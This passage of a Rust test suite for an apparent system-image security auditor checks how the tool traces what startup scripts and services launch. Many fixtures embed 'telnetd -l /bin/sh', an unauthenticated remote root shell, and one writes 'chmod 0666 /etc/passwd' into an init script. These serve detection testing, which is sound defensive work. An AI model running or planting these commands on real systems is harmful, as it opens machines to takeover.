            .file("/usr/bin/own", 0o755, format!("#!/bin/sh\n{body}\n"))
            .link("/usr/sbin/telnetd", "/bin/busybox");
        let startup = crate::facts::startup::Startup::read(&little.tree);
        let is_it = |one: &&crate::facts::startup::Started| {
            let own = one.words.first();
            own.is_some_and(|own| own.ends_with(b"telnetd"))
        };
        let only = |one: &crate::facts::startup::Started| {
            one.only.as_deref().unwrap_or("each time").to_string()
        };
        let all: Vec<String> = startup.started.iter().filter(is_it).map(only).collect();
        all.join("; ")
    };
    const DO: &str = "telnetd -l /bin/sh";
    for asks in [
        "[ -e /run/x ] && return 0\n return 1",
        "read v < /run/x\n case \"$v\" in yes) return 0;; esac\n return 1",
        "case \"$(cat /run/x)\" in yes) return 0;; *) return 1;; esac",
        "if grep -q yes /run/x; then return 0; fi\n return 1",
        "while read v; do [ \"$v\" = yes ] && return 0; done < /run/x\n return 1",
        "for v in $(cat /run/x); do [ \"$v\" = yes ] && return 0; done\n return 1",
        "inner() { [ -e /run/x ] && return 0; return 1; }\n inner",
    ] {
        for then in [
            format!("if want; then {DO}; fi"),
            format!("want && {DO}"),
            format!("want || exit 0\n{DO}"),
        ] {
            let body = format!("want() {{\n {asks}\n}}\n{then}");
            assert_eq!(started(&body), "only where `want` succeeds", "{body}");
        }
    }
    // The same in both places.
    let body = format!("want() {{\n [ -e /run/x ] && return 0\n return 0\n}}\nwant && {DO}");
    assert_eq!(started(&body), "each time");
    let body = format!("want() {{\n [ -e /run/x ] && return 1\n return 1\n}}\nwant && {DO}");
    assert_eq!(started(&body), "");
    // What was said before the function was called is of no account.
    let body = format!(
        "want() {{\n [ -e /run/x ] && return 0\n return 1\n}}\nwont() {{ return 1; }}\nwant\nwont || {DO}"
    );
    assert_eq!(started(&body), "each time");
}

/// openEuler's first start goes through a list of settings, and which file each
/// is for stands there: nothing is said for sure of a file that such a list
/// names, and nothing at all of a setting in it.
#[test]
fn what_a_script_changes_by_a_list_is_not_taken_for_what_is_there() {
    const HARDENS: &str = "#!/bin/bash\n\
        while getopts c: arg \"$@\"; do case $arg in c) list=$OPTARG ;; esac; done\n\
        grep -v '^#' $list | while read line; do\n\
        file=$(echo \"$line\" | cut -d@ -f3)\n\
        sed -i \"\\$a $(echo \"$line\" | cut -d@ -f4-)\" $file\ndone\n";
    const LIST: &str = "# not /etc/hosts\n1@m@/etc/ssh/sshd_config@StrictModes yes\n\
        2@m@/etc/sysctl.conf@net.ipv4.conf.all.accept_redirects@=0\n";
    let system = |script: &str, called: &str| {
        let little = with_ssh("StrictModes no\n");
        let start = "/etc/init.d/rcS";
        let before = std::fs::read_to_string(little.path(start)).unwrap();
        little
            .file(start, 0o755, format!("{before}{called}\n/usr/sbin/sshd\n"))
            .file("/usr/sbin/harden", 0o755, script)
            .file("/etc/harden.conf", 0o644, LIST)
            .file("/etc/sysctl.conf", 0o644, "# nothing\n")
            .file("/etc/hosts", 0o644, "")
            .file(
                "/boot/vmlinuz-6.12.1",
                0o644,
                crate::facts::kernel::make("6.12.1"),
            )
            .tools();
        little
    };
    let says = "`/usr/sbin/harden` changes files when the system starts by the list in \
                `/etc/harden.conf`, and that was not followed; it names `/etc/ssh/sshd_config` \
                and `/etc/sysctl.conf`.";
    let of_ssh = |little: &Little| {
        let rules = little.look(None);
        let rule = of(&rules, "ssh-server-settings");
        let one = rule.findings.iter().find(|one| one.what == "StrictModes");
        one.unwrap().why.clone()
    };
    let redirects = |little: &Little| {
        let rule = "kernel-runtime-settings";
        with(little, rule).contains(&"net.ipv4.conf.all.accept_redirects".to_string())
    };
    let called = "/usr/sbin/harden -c /etc/harden.conf";
    let little = system(HARDENS, called);
    assert!(
        little.limits().contains(&says.to_string()),
        "{:?}",
        little.limits()
    );
    assert!(of_ssh(&little).ends_with(
        "`/usr/sbin/harden` changes that file at the start, by a list that was not followed."
    ));
    assert!(!redirects(&little));
    // What no file sets yet, and only the list names, has no answer. That a line
    // is there already, or that the list is about something else, is one.
    let list = format!(
        "{LIST}3@m@/etc/ssh/sshd_config@MACs @hmac-sha2-512\n\
         4@m@/etc/ssh/sshd_config@AllowTcpForwarding @no\n\
         5@m@/etc/hosts@MaxAuthTries @3\n6@m@/etc/sysctl.conf@kernel.dmesg_restrict=@1\n"
    );
    little.file("/etc/harden.conf", 0o644, list).file(
        "/boot/config-6.12.1",
        0o644,
        "CONFIG_A=y\n# CONFIG_SECURITY_DMESG_RESTRICT is not set\n",
    );
    let fared = |little: &Little, rule: &str, row: &str| {
        let rules = little.look(None);
        let rule = of(&rules, rule);
        let fails = rule.findings.iter().any(|one| one.what == row);
        let open = rule.unanswered.iter().any(|one| one == row);
        assert!(!(fails && open), "{row}");
        let note = rule.note.clone().unwrap_or_default();
        let by_the_list = "Nothing but the list in `/etc/harden.conf`, by which \
                           `/usr/sbin/harden` changes files at the start, decides about ";
        let is_said = note.split(by_the_list).skip(1).any(|rest| {
            let these = rest.split(';').next().unwrap_or_default();
            these.contains(&format!("`{row}`"))
        });
        assert_eq!(open, is_said, "{row}: {note}");
        (fails, open)
    };
    let (ssh, kernel) = ("ssh-server-settings", "kernel-settings");
    for (rule, row, wanted) in [
        (ssh, "MACs", (false, true)),
        (ssh, "DisableForwarding", (false, true)),
        (ssh, "MaxAuthTries", (true, false)),
        (ssh, "StrictModes", (true, false)),
        (kernel, "CONFIG_SECURITY_DMESG_RESTRICT", (false, true)),
    ] {
        assert_eq!(fared(&little, rule, row), wanted, "{row}");
    }
    little
        .file(
            "/etc/ssh/sshd_config",
            0o600,
            "MACs hmac-md5\nPermitTunnel yes\n",
        )
        .file("/etc/sysctl.conf", 0o644, "kernel.dmesg_restrict=0\n");
    for (rule, row) in [
        (ssh, "MACs"),
        (ssh, "DisableForwarding"),
        (kernel, "CONFIG_SECURITY_DMESG_RESTRICT"),
    ] {
        assert_eq!(fared(&little, rule, row), (true, false), "{row}");
    }
    // It only reads the list, it changes one file whose name it has, and nobody
    // starts it.
    for (script, called) in [
        ("#!/bin/sh\ngrep -v '^#' $2\n", called),
        ("#!/bin/sh\ngrep -v '^#' $2\necho x >> /etc/motd\n", called),
        // What it reads in is a part of it, and a file with a format of its own
        // says something else.
        (
            "#!/bin/sh\n. $2\nsed -i s/a/b/ $(find /srv -name x)\n",
            called,
        ),
        (HARDENS, "/usr/sbin/harden -c /etc/inittab"),
        (HARDENS, "true"),
    ] {
        let little = system(script, called);
        assert!(
            !little.limits().join(" ").contains("by the list"),
            "{script}"
        );
        assert!(!of_ssh(&little).contains("by a list"), "{script}");
        assert!(redirects(&little), "{script}");
    }
}

/// Dracut looks for each of its parts by a pattern, in a directory with some
/// hundred of them, and a system may start it in many ways.
#[test]
fn a_script_may_look_through_a_directory_for_each_of_many_names() {
    let little = good();
    let start = "/etc/init.d/rcS";
    let before = std::fs::read_to_string(little.path(start)).unwrap();
    for number in 0..200 {
        little.file(&format!("/usr/lib/parts/{number:03}part"), 0o644, "");
    }
    let lines: String = (0..700)
        .map(|number| format!("for x in /usr/lib/parts/???own-{number}; do sync; done\n"))
        .collect();
    little
        .file(
            start,
            0o755,
            format!("{before}{lines}chmod 0666 /etc/passwd\n"),
        )
        .tools();
    let rules = little.look(None);
    let limits = little.limits().join(" ");
    assert!(!limits.contains("oo many files"), "{limits}");
    let found = &of(&rules, "account-files-protected").findings;
    assert!(
        found
            .iter()
            .any(|one| one.what == "/etc/init.d/rcS: /etc/passwd"),
        "{found:#?}"
    );
}

/// Why each server of the kind is started, for whoever starts `/usr/bin/own`.
fn told_of(little: &Little) -> String {
    let startup = crate::facts::startup::Startup::read(&little.tree);
    let is_it = |one: &&crate::facts::startup::Started| {
        let own = one.words.first();
        own.is_some_and(|own| own.ends_with(b"telnetd"))
    };
    let only = |one: &crate::facts::startup::Started| {
        one.only.as_deref().unwrap_or("each time").to_string()
    };
    let all: Vec<String> = startup.started.iter().filter(is_it).map(only).collect();
    all.join("; ")
}

/// A service that runs `/usr/bin/own`, with a line of its own.
pub(super) fn a_service_with(line: &str, body: &str) -> Little {
    let little = with_systemd();
    little.tools();
    little
        .file(
            "/usr/lib/systemd/system/own.service",
            0o644,
            format!("[Service]\n{line}\nExecStart=/usr/bin/own\n"),
        )
        .link(
            "/etc/systemd/system/multi-user.target.wants/own.service",
            "/usr/lib/systemd/system/own.service",
        )
        .file("/usr/bin/own", 0o755, format!("#!/bin/sh\n{body}\n"))
        .link("/usr/sbin/telnetd", "/bin/busybox");
    little
}

/// A script often asks somebody what to do where it has a terminal, and does
/// something else without one. What systemd, cron and udev start has none, as
/// long as nobody gives it one: `systemd.exec(5)`, `StandardInput=`.
#[test]
fn what_a_menu_would_do_is_not_done_where_there_is_no_terminal() {
    const DO: &str = "telnetd -l /bin/sh";
    let asks = [
        "[ -t 0 ]",
        "[[ -t 0 ]]",
        "test -t 0",
        "tty -s",
        "[ -t 0 -a -e /etc ]",
        "[ ! -t 0 ] || true && [ -t 0 ]",
        "[ -t 0 ] && [ -t 1 ]",
        "is_asked() { [ -t 0 ]; }; is_asked",
        "[ -t 0 ] && A=1 || A=0; [ $A = 1 ]",
        "[[ $A == [01] ]] || { [[ -t 0 ]] && A=1 || A=0; }; [[ $A == 1 ]]",
        "f() { [[ $A == [01] ]] || { [[ -t 0 ]] && A=1 || A=0; }; }; f; (( $A ))",
        // Whoever would show a question cannot.
        "whiptail --yesno 'Now?' 9 9",
        "[ \"$(whiptail --menu x 9 9 a b 3>&1 1>&2 2>&3)\" = a ]",
        "A=$(dialog --menu x 9 9 a b 3>&1 1>&2; echo $? > /tmp/x); [ \"$A\" ]",
    ];
    for asks in asks {
        for (body, wanted) in [
            (format!("if {asks}; then {DO}; fi"), ""),
            (format!("if {asks}; then exit 0; fi\n{DO}"), "each time"),
        ] {
            let little = a_service_with("", &body);
            assert_eq!(told_of(&little), wanted, "{body}");
        }
    }
    let menu = format!("[ -t 0 ] && {DO}");
    let says = format!("[ -t 1 ] && {DO}");
    let perhaps = |number: u8| format!("only where `[ -t {number} ]` succeeds");
    for (line, body, wanted) in [
        ("StandardInput=tty", &menu, perhaps(0)),
        (
            "StandardInput=tty-force\nTTYPath=/dev/tty2",
            &menu,
            perhaps(0),
        ),
        ("StandardInput=null", &menu, String::new()),
        (
            "StandardInput=tty",
            &format!("whiptail --yesno x 9 9 && {DO}"),
            "only where `whiptail --yesno x 9 9` succeeds".to_string(),
        ),
        // What it puts out is seen there, and nobody can answer.
        ("StandardOutput=tty", &menu, String::new()),
        ("StandardOutput=journal+console", &menu, String::new()),
        ("StandardOutput=tty", &says, perhaps(1)),
        ("StandardInput=tty", &says, perhaps(1)),
        ("StandardOutput=journal", &says, String::new()),
        // The number is not one that anybody can answer for.
        ("", &format!("[ -t 7 ] && {DO}"), perhaps(7)),
        // It takes one by itself.
        ("", &format!("exec < /dev/tty1\n{menu}"), perhaps(0)),
        (
            "",
            &format!("exec 0<> /dev/console 1>&0\n{menu}"),
            perhaps(0),
        ),
        ("", &format!("exec < /etc/hostname\n{menu}"), String::new()),
    ] {
        let little = a_service_with(line, body);
        assert_eq!(told_of(&little), wanted, "{line}: {body}");
    }
    // Whoever is started by a start script, or logs in, has one perhaps.
    let started = |path: &str, text: &str| {
        let little = with_systemd();
        little.tools();
        little
            .file(path, 0o755, text)
            .file("/usr/bin/own", 0o755, format!("#!/bin/sh\n{menu}\n"))
            .link("/usr/sbin/crond", "/bin/busybox")
            .link("/usr/bin/crontab", "/bin/busybox")
            .file("/usr/lib/systemd/systemd-udevd", 0o755, linked().bytes())
            .link("/usr/sbin/telnetd", "/bin/busybox")
            .link("/sbin/agetty", "/bin/busybox");
        for (unit, starts) in [
            ("cron.service", "/usr/sbin/crond -f"),
            ("tty.service", "-/sbin/agetty --autologin root tty1"),
        ] {
            let path = format!("/usr/lib/systemd/system/{unit}");
            let wants = format!("/etc/systemd/system/multi-user.target.wants/{unit}");
            little.link(&wants, &path).file(
                &path,
                0o644,
                format!("[Service]\nExecStart={starts}\n"),
            );
        }
        told_of(&little)
    };
    assert_eq!(started("/etc/profile", "/usr/bin/own\n"), perhaps(0));
    assert_eq!(started("/etc/crontab", "* * * * * root /usr/bin/own\n"), "");
    assert_eq!(
        started("/etc/udev/rules.d/9-own.rules", "RUN+=\"/usr/bin/own\"\n"),
        ""
    );
    // The same words of the same script, once with and once without.
    let little = a_service_with("", &menu);
    little
        .file(
            "/usr/lib/systemd/system/other.service",
            0o644,
            "[Service]\nStandardInput=tty\nExecStart=/usr/bin/own\n",
        )
        .link(
            "/etc/systemd/system/multi-user.target.wants/other.service",
            "/usr/lib/systemd/system/other.service",
        );
    assert_eq!(told_of(&little), perhaps(0));
}

/// `getopts` goes through the words that a script is given: where these are
/// known, so is what it does for them.
#[test]
fn a_script_does_what_the_options_say_that_it_is_given() {
    const SAVES: &str = "count=7\nuser=\nwhile getopts u:c:qt opt; do\n case $opt in\n \
        u) user=$OPTARG;;\n c) count=$OPTARG;;\n q) quiet=1;;\n t) telnetd -l /bin/sh;;\n \
        *) exit 1;;\n esac\ndone\nshift $((OPTIND - 1))\n\
        [ -z \"$user\" ] || busybox telnetd -l \"$user\"\n[ \"$1\" = last ] && telnetd -l $count\n";
    let words = |given: &str| {
        let little = a_service_with("", &format!("/usr/bin/saves {given}"));
        little.file("/usr/bin/saves", 0o755, format!("#!/bin/sh\n{SAVES}"));
        let startup = crate::facts::startup::Startup::read(&little.tree);
        let is_it = |one: &&crate::facts::startup::Started| one.words.contains(&b"-l".to_vec());
        let told = |one: &crate::facts::startup::Started| {
            let last = one.words.last().cloned().unwrap_or_default();
            let last = String::from_utf8(last).unwrap();
            let only = one.only.as_deref().map(|only| format!(" ({only})"));
            format!("{last}{}", only.unwrap_or_default())
        };
        let all: Vec<String> = startup.started.iter().filter(is_it).map(told).collect();
        all.join("; ")
    };
    for (given, wanted) in [
        ("last", "7"),
        ("-c 5 last", "5"),
        ("-c5 last", "5"),
        ("-q -c 5 -- last", "5"),
        ("-qc 5 last", "5"),
        ("-c 5 other", ""),
        ("-t other", "/bin/sh"),
        ("-qt last", "/bin/sh; 7"),
        ("-u root last", "root; 7"),
        ("-x last", ""),
        // Only a word in front is an option.
        ("last -t", "7"),
    ] {
        assert_eq!(words(given), wanted, "{given}");
    }
    // Nobody knows what is in the first one.
    let found = words("$(cat /run/x) last");
    assert!(found.contains("/bin/sh (only where"), "{found}");
}

/// What a script has in a variable another one that it starts gets only where
/// somebody exports it: `environ(7)`.
#[test]
fn another_script_gets_only_what_is_exported() {
    let told = |line: &str, body: &str| {
        let little = a_service_with(line, body);
        little.file(
            "/usr/bin/child",
            0o755,
            "#!/bin/sh\n[ \"$X\" = 1 ] && telnetd -l /bin/sh\n",
        );
        told_of(&little)
    };
    for body in [
        "export X=1\nchild",
        "X=1\nexport X\nchild",
        "export X\nX=1\nchild",
        "X=1 child",
        "env X=1 child",
        "X=0\nX=1 child",
        "set -a\nX=1\nset +a\nchild",
        "set -e -o allexport\nX=1\nchild",
        "declare -x X=1\nchild",
        "f() { export X=1; }\nf\nchild",
        "exec env X=1 /usr/bin/child",
        "sh -c 'X=1 child'",
    ] {
        assert_eq!(told("", body), "each time", "{body}");
    }
    assert_eq!(told("Environment=X=1", "child"), "each time");
    for body in [
        "X=1\nchild",
        "X=1\neval \"$(apt-config shell Y Dir::Cache/d)\"\nchild",
        "X=1\neval \"echo '$(cat /run/x)' > /etc/hostname\"\nchild",
        "X=1\neval \"Y=$(cat /run/x)\"\nchild",
        // There is no such file, whichever it is.
        "X=1\n. $HOME/.settings\nchild",
        "X=1\n. ~/.settings\nchild",
        "X=1\n. /etc/own/$(cat /run/x)/settings\nchild",
        "X=1\nexport Y\nchild",
        "set -e\nX=1\nchild",
        "declare -i X=1\nchild",
        "f() { local X=1; child; }\nf",
        "export X=1\nX=0 child",
        "X=1 other\nchild",
    ] {
        assert_eq!(told("", body), "", "{body}");
    }
    for body in [
        "[ -e /run/x ] && export X\nX=1\nchild",
        "X=1\nexport $(cat /run/names)\nchild",
        "eval \"$(cat /run/settings)\"\nX=1\nchild",
        "eval \"$(cat /run/x) y\"\nX=1\nchild",
        ". /etc/$(cat /run/x)\nX=1\nchild",
        ". /run/$(cat /run/x)/settings\nX=1\nchild",
        ". /usr/$(cat /run/x)/child\nX=1\nchild",
        "eval \"export $(cat /run/x)=y\"\nX=1\nchild",
        "export X=1\neval $(apt-config shell Y Dir::Cache/d X Dir::State/d)\nchild",
        ". /run/settings\nX=1\nchild",
        "X=$(cat /run/x) child",
    ] {
        let only = "only where `[ \"$X\" = 1 ]` succeeds";
        assert_eq!(told("", body), only, "{body}");
    }
}

/// A script that only a function starts which nobody is seen to call is read, and
/// what that one starts is named: menus call each other for ever.
#[test]
fn a_script_that_two_functions_away_starts_is_named_and_not_read() {
    let system = |body: &str| {
        let little = a_service_with("", body);
        little
            .file("/usr/bin/near", 0o755, "#!/bin/sh\nfar\n")
            .file("/usr/bin/far", 0o755, "#!/bin/sh\ntelnetd -l /bin/sh\n");
        little
    };
    let little = system("menu() { near; }\ntrue");
    assert_eq!(told_of(&little), "");
    let rules = little.look(None);
    let note = of(&rules, REMOTE).note.clone().unwrap_or_default();
    assert!(
        note.contains("1 script was not read") && note.contains("`/usr/bin/far`"),
        "{note}"
    );
    let little = system("menu() { far; }\ntrue");
    let only = "nothing is seen to call the function `menu` that it stands in";
    assert_eq!(told_of(&little), only);
    // It is started otherwise, too.
    let little = system("menu() { near; }\n[ -e /run/x ] && near");
    assert_eq!(told_of(&little), "only where `[ -e /run/x ]` succeeds");
    let rules = little.look(None);
    let note = of(&rules, REMOTE).note.clone().unwrap_or_default();
    assert!(!note.contains("/usr/bin/far"), "{note}");
}

/// A file that one script writes when the system starts and another one reads in:
/// it changes the variables that are set in it, and no others.
#[test]
fn what_is_read_in_changes_only_what_it_sets() {
    let told = |writes: &str| {
        let body = "X=1\n. /run/own/env\n[ $X = 1 ] || telnetd -l /bin/sh";
        let little = a_service_with("ExecStartPre=/usr/bin/writes", body);
        little.file("/usr/bin/writes", 0o755, format!("#!/bin/sh\n{writes}\n"));
        told_of(&little)
    };
    for writes in [
        "echo \"MODEL=$(uname -r)\" > /run/own/env",
        "printf 'A=b\\nC=d\\n' > /run/own/env",
        "cat > /run/own/env <<E\n# Of this machine\nexport MODEL='$1 x'\nNAME=$2\nE",
        "echo A=1 > /run/own/env\n[ -e /run/x ] && echo \"B=$1\" >> /run/own/env",
        "case $1 in a) echo A=1 > /run/own/env;; *) echo B=1 > /run/own/env;; esac",
    ] {
        assert_eq!(told(writes), "", "{writes}");
    }
    for writes in [
        "",
        "own-tool > /run/own/env",
        "echo \"X=$1\" > /run/own/env",
        "echo A=1 > /run/own/env\n[ -e /run/x ] && echo \"X=$1\" >> /run/own/env",
        "echo \"$(cat /run/y)\" > /run/own/env",
        "echo \"$(cat /run/y)=1\" > /run/own/env",
        "echo 'A=1; own-tool' > /run/own/env",
        "cp /mnt/env /run/own/env",
    ] {
        let only = "only where `[ $X = 1 ]` fails";
        assert_eq!(told(writes), only, "{writes}");
    }
}

/// A script logs somebody in, and who that is only the running system knows: it
/// is one of the accounts, and not the next word.
#[test]
fn whoever_is_logged_in_by_a_script_is_an_account() {
    for line in [
        "exec agetty -a $(cat /run/who) -J tty1",
        "exec /sbin/agetty --autologin \"$(cat /run/who)\" --noclear tty1",
        "login -f $(cat /run/who) TERM=linux",
    ] {
        let little = a_service_with("StandardInput=tty", line);
        little
            .link("/sbin/agetty", "/bin/busybox")
            .link("/bin/login", "/bin/busybox")
            .file(
                "/etc/passwd",
                0o644,
                "root:x:0:0:root:/root:/bin/sh\ndev:x:1000:1000::/home/dev:/bin/sh\n",
            )
            .file("/home/dev/.profile", 0o644, "telnetd -l /bin/sh\n");
        assert_eq!(told_of(&little), "each time", "{line}");
        let rules = little.look(None);
        let note = of(&rules, REMOTE).note.clone().unwrap_or_default();
        assert!(!note.contains("is no account"), "{line}: {note}");
    }
}

/// Which unit a script starts can be a word that nobody knows here. That is said
/// where systemd is there to hear it.
#[test]
fn a_unit_without_a_name_is_told_where_there_is_somebody_who_starts_it() {
    const DO: &str = "systemctl start $(cat /run/one)\nsystemctl start x@$(cat /run/one).service";
    let little = a_service_with("", DO);
    let limits = note(&little);
    for says in [
        "`/usr/bin/own` starts a unit, and nothing here says which one that is",
        "`/usr/bin/own` starts the unit `x@$().service`, and nothing here says which one that is",
    ] {
        assert!(limits.contains(says), "{limits}");
    }
    let little = good();
    little.tools();
    little
        .file("/etc/init.d/rcS", 0o755, "#!/bin/sh\n/usr/bin/own\n")
        .file("/usr/bin/own", 0o755, format!("#!/bin/sh\n{DO}\n"));
    let limits = note(&little);
    assert!(!limits.contains("nothing here says which"), "{limits}");
}

/// A script often changes a setting of a display manager by which nothing is
/// started, with a word that nobody knows here: what the file starts is as before.
/// One that it does start is read.
#[test]
fn a_changed_setting_that_starts_nothing_is_no_open_question() {
    const CONFIG: &str = "/etc/lightdm/lightdm.conf";
    let with = |script: &str| {
        let little = a_service_with("", script);
        little
            .file("/usr/sbin/lightdm", 0o755, linked().bytes())
            .file(
                CONFIG,
                0o644,
                "[Seat:*]\n#autologin-user=\ngreeter-setup-script=/usr/bin/one\n",
            )
            .file("/usr/bin/one", 0o755, "#!/bin/sh\ntrue\n")
            .file("/usr/bin/two", 0o755, "#!/bin/sh\ntelnetd -l /bin/sh\n");
        (told_of(&little), little.limits().join("\n"))
    };
    let start = "/usr/sbin/lightdm &\n";
    let user = "s/^\\(#\\|\\)autologin-user=.*/autologin-user=$(cat /run/user)/";
    // Beside another file that is written and starts something.
    let more = "echo '@reboot root /usr/bin/one' > /etc/cron.d/x";
    let (told, limits) = with(&format!("{start}sed {CONFIG} -i -e \"{user}\"\n{more}"));
    assert_eq!(told, "");
    assert!(!limits.contains("was not read"), "{limits}");
    let (told, limits) = with(&format!(
        "{start}sed -i 's,/usr/bin/one,/usr/bin/two,' {CONFIG}"
    ));
    assert_eq!(told, "each time", "{limits}");
}

/// Nobody has an empty password where a console logs somebody in by itself, and
/// nobody is asked for one there either: the answer about empty ones says so.
#[test]
fn whoever_is_logged_in_by_itself_is_named_beside_the_empty_passwords() {
    let of_a_unit = |line: &str| {
        let little = with_systemd();
        little
            .file("/sbin/agetty", 0o755, linked().bytes())
            .file(
                "/usr/lib/systemd/system/tty.service",
                0o644,
                format!("[Service]\nExecStart={line}\n"),
            )
            .link(
                "/etc/systemd/system/multi-user.target.wants/tty.service",
                "/usr/lib/systemd/system/tty.service",
            );
        let rules = little.look(None);
        let rule = of(&rules, "no-empty-password");
        assert_eq!(rule.outcome, Outcome::Pass, "{rule:?}");
        rule.note.clone().unwrap_or_default()
    };
    const ENDS: &str = "nobody is asked for a password there, and that is no empty one.";
    let note = of_a_unit("-/sbin/agetty --autologin root --noclear tty1 linux");
    let says = format!("`/usr/lib/systemd/system/tty.service` logs `root` in by itself: {ENDS}");
    assert!(note.contains(&says), "{note}");
    let note = of_a_unit("-/sbin/agetty --noclear tty1 linux");
    assert!(!note.contains(ENDS), "{note}");
    let little = good();
    little.file(
        "/etc/inittab",
        0o644,
        "::sysinit:/etc/init.d/rcS\ntty1::askfirst:-/bin/sh\n",
    );
    let rules = little.look(None);
    let note = of(&rules, "no-empty-password")
        .note
        .clone()
        .unwrap_or_default();
    let says = format!("`/etc/inittab` logs `root` in by itself: {ENDS}");
    assert!(note.contains(&says), "{note}");
}

/// What a sum comes to is known where it is the same for each value that a
/// variable may have, and so is what an extended pattern fits.
#[test]
fn a_sum_and_a_pattern_are_answered_as_far_as_they_are_known() {
    const DO: &str = "telnetd -l /bin/sh";
    let told = |body: &str| told_of(&a_service_with("", &body.replace("DO", DO)));
    let maybe = "[ -e /run/x ] && a=1 || a=0\n";
    for (question, wanted) in [
        ("(( $a == -1 )) && DO", ""),
        ("(( a >= 0 )) && DO", "each time"),
        ("if (( a > 1 )); then DO; else true; fi", ""),
        ("(( a == 1 )) && DO", "only where `(( a == 1 ))` succeeds"),
        ("(( a++ > 1 )) && DO", "only where `(( a++ > 1 ))` succeeds"),
        (
            "(( $(cat /run/y) == 1 )) && DO",
            "only where `(( $(cat /run/y) == 1 ))` succeeds",
        ),
    ] {
        assert_eq!(told(&format!("{maybe}{question}")), wanted, "{question}");
    }
    for (question, wanted) in [
        ("[[ -1 =~ ^-?1$ ]] && DO", "each time"),
        ("[[ 11 =~ ^-?1$ ]] && DO", ""),
        ("a=v1.20; [[ $a =~ ^v[0-9]+\\.[0-9]+$ ]] && DO", "each time"),
        ("a=v1x20; [[ $a =~ ^v[0-9]+\\.[0-9]+$ ]] && DO", ""),
        ("[[ abc =~ b|x ]] && DO", "each time"),
        (
            "[[ abc =~ \"b\" ]] && DO",
            "only where `[[ abc =~ \"b\" ]]` succeeds",
        ),
        (
            "[[ abc =~ $1 ]] && DO",
            "only where `[[ abc =~ $1 ]]` succeeds",
        ),
        (
            "[[ $(cat /run/x) =~ ^a ]] && DO",
            "only where `[[ $(cat /run/x) =~ ^a ]]` succeeds",
        ),
    ] {
        assert_eq!(told(question), wanted, "{question}");
    }
}

/// What a script does that starts itself again, as one that waits for others or
/// goes into a room of its own does.
#[test]
fn a_script_that_starts_itself_again_is_read_with_what_it_is_told() {
    let told = |body: &str| {
        let little = a_service_with("", body);
        for tool in ["flock", "readlink", "basename", "dirname"] {
            little.file(&format!("/usr/bin/{tool}"), 0o755, linked().bytes());
        }
        told_of(&little)
    };
    for body in [
        "[ \"$1\" = inner ] || exec \"$0\" inner\ntelnetd -l /bin/sh",
        "if [ \"$1\" != inner ]; then $0 inner; exit; fi\ntelnetd -l /bin/sh",
        "case \"$1\" in inner) telnetd -l /bin/sh;; *) sh \"$0\" inner;; esac",
        "[ \"$1\" = inner ] || exec flock /run/own \"$0\" inner\ntelnetd -l /bin/sh",
        "me=$(readlink -f \"$0\"); [ \"$1\" = inner ] || exec $me inner\ntelnetd -l /bin/sh",
        "[ \"$1\" = inner ] || exec \"$(dirname \"$0\")/$(basename \"$0\")\" inner\ntelnetd -l /bin/sh",
    ] {
        assert_eq!(told(body), "each time", "{body}");
    }
    // One that never comes to it, and one that never ends.
    assert_eq!(told("[ \"$1\" = 0 ] && telnetd -l /bin/sh\n\"$0\" 1"), "");
    assert_eq!(told("\"$0\" \"$@\" x\n[ $# = 200 ] && true"), "");
}

/// What one script leaves open at another time than at the start costs no answer,
/// and is one sentence, however many of its commands do.
#[test]
fn what_one_script_leaves_open_at_another_time_is_said_once() {
    let line = |to: usize| format!("/usr/sbin/growit /etc /srv/{to}\n");
    let lines: String = (0..5).map(line).collect();
    let little = a_service_with("ExecStop=/usr/sbin/copies\n", "true");
    little
        .file("/usr/sbin/growit", 0o755, linked().bytes())
        .file("/usr/sbin/copies", 0o755, format!("#!/bin/sh\n{lines}"));
    let said = little.limits();
    let said: Vec<_> = said.iter().filter(|one| one.contains("growit")).collect();
    let rules = little.look(None);
    assert_eq!(of(&rules, "one-root-account").outcome, Outcome::Pass);
    assert_eq!(said.len(), 1, "{said:?}");
    let ends = "4 more commands of it leave it as open.";
    assert!(said[0].ends_with(ends), "{said:?}");
}

/// As the scripts of Debian do that have a frame: the frame reads them again, and
/// they know by then that they are in one.
#[test]
fn a_script_that_its_frame_reads_again_comes_to_an_end() {
    let of = |first: &str, frame: &str| {
        let body = format!("{first}\ndo_it() {{ telnetd -l /bin/sh; }}");
        let little = a_service_with("", &body);
        little.file("/usr/lib/more", 0o644, "[ -e /run/x ] && . /run/x\n");
        little.file("/usr/lib/frame", 0o644, frame);
        let limits = little.limits().join("\n");
        assert!(!limits.contains("more commands in it"), "{first}: {limits}");
        told_of(&little)
    };
    let whole = "name=\"$1\"\nshift\n. /usr/lib/more\n. \"$name\"\ndo_it\n";
    let first = "if [ true != \"$FRAMED\" ]; then\n  \
                 set \"$0\" \"$@\"; FRAMED=true . /usr/lib/frame\nfi";
    let said = of(first, whole);
    assert!(said == "each time" || said.contains("$FRAMED"), "{said}");
    // Whoever does not know it is read again and again, and that ends as well.
    of(
        "set \"$0\"; . /usr/lib/frame",
        "[ -e /run/y ] && . \"$1\"\ndo_it\n",
    );
}

/// Started by way of a link it has another name, and does something else.
#[test]
fn what_a_script_does_goes_by_its_name() {
    let by = |starts: &str, body: &str| {
        let little = a_service_with("", starts);
        for tool in ["basename", "dirname", "readlink"] {
            little.file(&format!("/usr/bin/{tool}"), 0o755, linked().bytes());
        }
        little.file("/usr/lib/own/all", 0o755, format!("#!/bin/sh\n{body}\n"));
        little.file(
            "/usr/lib/own/more",
            0o644,
            "more() { telnetd -l /bin/sh; }\n",
        );
        little.link("/usr/bin/one", "/usr/lib/own/all");
        told_of(&little)
    };
    let (link, itself) = ("/usr/bin/one", "/usr/lib/own/all");
    for body in [
        "case \"$0\" in */one) telnetd -l /bin/sh;; esac",
        "case \"${0##*/}\" in one) telnetd -l /bin/sh;; all) true;; esac",
        "[ \"$(basename \"$0\")\" = one ] && telnetd -l /bin/sh",
        "if [ \"$0\" = /usr/lib/own/all ]; then true; else telnetd -l /bin/sh; fi",
    ] {
        for starts in [
            link,
            "one",
            "sh /usr/bin/one x",
            "nice -n 5 one",
            "cd /; exec one",
        ] {
            assert_eq!(by(starts, body), "each time", "{starts}: {body}");
        }
        assert_eq!(by(itself, body), "", "{body}");
        // Whichever comes first.
        for both in [[link, itself], [itself, link]] {
            assert_eq!(by(&both.join("\n"), body), "each time", "{both:?}: {body}");
        }
        // Here nobody says which name it is.
        let said = by("cd /usr/bin; sh ./one", body);
        assert!(!said.is_empty(), "{body}: {said}");
    }
    // What lies beside it is read in.
    let beside = ". \"$(dirname \"$0\")/more\"; more";
    assert_eq!(by(itself, beside), "each time");
    assert_eq!(by(link, beside), "");
